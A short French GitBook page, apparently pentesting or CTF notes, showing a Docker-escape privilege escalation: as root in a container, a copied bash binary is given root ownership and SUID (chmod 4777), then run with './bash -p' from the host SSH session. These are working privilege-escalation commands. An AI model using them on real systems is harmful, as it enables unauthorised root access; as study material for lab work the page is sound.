---
icon: docker
---

# Évasion Docker (manipulation des permissions SUID) - Élévation de privilèges Linux

### Bash SUID depuis le Docker

Puisque dans le conteneur Docker, nous sommes root, nous allons copier le binaire bash depuis le host normal de la machine dans le répertoire home de `augustus` :

```
cp /bin/bash .
```

<figure><img src="../../.gitbook/assets/image (1301).png" alt="" width="556"><figcaption></figcaption></figure>

Depuis le root du Docker, nous allons autoriser le groupe root pour ce fichier bash et les permissions SUID afin qu'il s'exécute comme root :

```bash
chown root:root bash
chmod 4777 bash
```

Nous retournons sur le SSH et nous voyons :

`-rwsrwxrwx 1 root root 1234376 Oct 28 11:35 bash`

<figure><img src="../../.gitbook/assets/image (1302).png" alt=""><figcaption></figcaption></figure>

`./bash -p`
